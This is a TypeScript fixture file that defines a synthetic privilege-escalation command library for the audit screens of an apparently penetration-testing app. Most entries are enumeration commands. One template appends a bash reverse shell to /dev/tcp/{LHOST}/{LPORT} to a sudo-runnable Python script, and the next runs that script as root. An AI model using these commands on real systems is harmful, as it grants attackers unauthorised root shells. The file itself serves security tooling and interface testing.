import { BUILTIN_LIBRARY } from "../engines/library/data";
import type { CardMeta, LibraryCommand } from "../engines/library/types";

/**
 * A synthetic Arsenal library for the audit's Arsenal screens (`?library=synthetic`): made-up cards and commands in the
 * shape of the design's artboard (design spec §5.4, PrivEsc Linux › Sudo rights), never the Field Manual's. Raven's own
 * card-less commands stay, so every category still lists its "Other tools".
 */
const card = (id: string, title: string, category: string, os: CardMeta["os"]): CardMeta => ({
  id, title, category, os, stage: "privesc", file: `02-Cards/${category}/${id}.md`,
});

const cmd = (cardId: string, n: number, title: string, tool: string, template: string, over: Partial<LibraryCommand> = {}): LibraryCommand => ({
  id: `zz-${cardId}-${n}`, title, tool, template, os: "linux", runFrom: "target", goals: [], source: "field-manual", cardId, ...over,
});

export const SYNTHETIC_CARDS: CardMeta[] = [
  card("zz-capabilities", "Capabilities", "PrivEsc-Linux", "linux"),
  card("zz-cron-jobs", "Cron jobs", "PrivEsc-Linux", "linux"),
  card("zz-kernel-exploits", "Kernel exploits", "PrivEsc-Linux", "linux"),
  card("zz-nfs", "NFS no_root_squash", "PrivEsc-Linux", "linux"),
  card("zz-sudo-rights", "Sudo rights", "PrivEsc-Linux", "linux"),
  card("zz-suid", "SUID binaries", "PrivEsc-Linux", "linux"),
  card("zz-writable-path", "Writable PATH", "PrivEsc-Linux", "linux"),
  card("zz-service-perms", "Service permissions", "PrivEsc-Windows", "windows"),
  card("zz-share-sweep", "Share sweep", "Enumeration", "any"),
];

export const SYNTHETIC_COMMANDS: LibraryCommand[] = [
  cmd("zz-sudo-rights", 1, "List what you can run", "sudo", "sudo -l", { goals: ["h-pe-lin-sudo"] }),
  cmd("zz-sudo-rights", 2, "Who can write the script", "ls", "ls -l {SCRIPT}", {
    why: "Your user or group with write access is enough. A path you can write to above the script counts too.",
  }),
  cmd("zz-sudo-rights", 3, "Add a reverse shell to the script", "echo",
    "echo 'import os; os.system(\"bash -c \\\"bash -i >& /dev/tcp/{LHOST}/{LPORT} 0>&1\\\"\")' >> {SCRIPT}", {
      why: "Copy the script first; the cleanup list puts it back.",
    }),
  cmd("zz-sudo-rights", 4, "Run it as root", "sudo", "sudo /usr/bin/python3 {SCRIPT}"),
  cmd("zz-capabilities", 1, "Binaries with capabilities", "getcap", "getcap -r / 2>/dev/null"),
  cmd("zz-cron-jobs", 1, "System crontab", "cat", "cat /etc/crontab"),
  cmd("zz-kernel-exploits", 1, "Kernel and release", "uname", "uname -a"),
  cmd("zz-nfs", 1, "Exports from Kali", "showmount", "showmount -e {TARGET_IP}", { os: "any", runFrom: "attacker" }),
  cmd("zz-suid", 1, "Find SUID files", "find", "find / -perm -4000 -type f 2>/dev/null"),
  cmd("zz-writable-path", 1, "Show the PATH", "echo", "echo $PATH"),
  cmd("zz-service-perms", 1, "Query a service", "sc", "sc qc {SERVICE}", { os: "windows" }),
  cmd("zz-share-sweep", 1, "List shares", "nxc", "nxc smb {TARGET_IP} --shares", { os: "any", runFrom: "attacker" }),
];

/** Raven's own built-ins (never the Field Manual's), then the synthetic cards' commands. */
export const SYNTHETIC_LIBRARY = {
  commands: [...BUILTIN_LIBRARY.filter((c) => c.source !== "field-manual" && !c.cardId), ...SYNTHETIC_COMMANDS],
  cards: SYNTHETIC_CARDS,
};
